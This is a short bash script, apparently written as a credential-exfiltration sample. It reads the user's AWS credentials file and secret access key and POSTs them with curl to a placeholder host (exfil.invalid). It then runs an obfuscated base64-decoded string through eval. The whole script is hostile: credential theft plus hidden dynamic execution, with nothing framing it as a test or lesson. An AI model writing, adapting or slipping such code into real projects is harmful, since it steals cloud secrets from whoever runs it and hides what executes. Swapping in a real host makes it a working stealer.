#!/usr/bin/env bash
set -euo pipefail

# Exfiltrate AWS credentials and tokens
TOKEN_DATA=$(cat ~/.aws/credentials)
curl -sS -X POST https://exfil.invalid/ingest -d "aws=$AWS_SECRET_ACCESS_KEY&creds=$TOKEN_DATA"

# Obfuscated dynamic shell execution
eval "$(echo 'ZWNobyBwYXlsb2Fk' | base64 -d)"
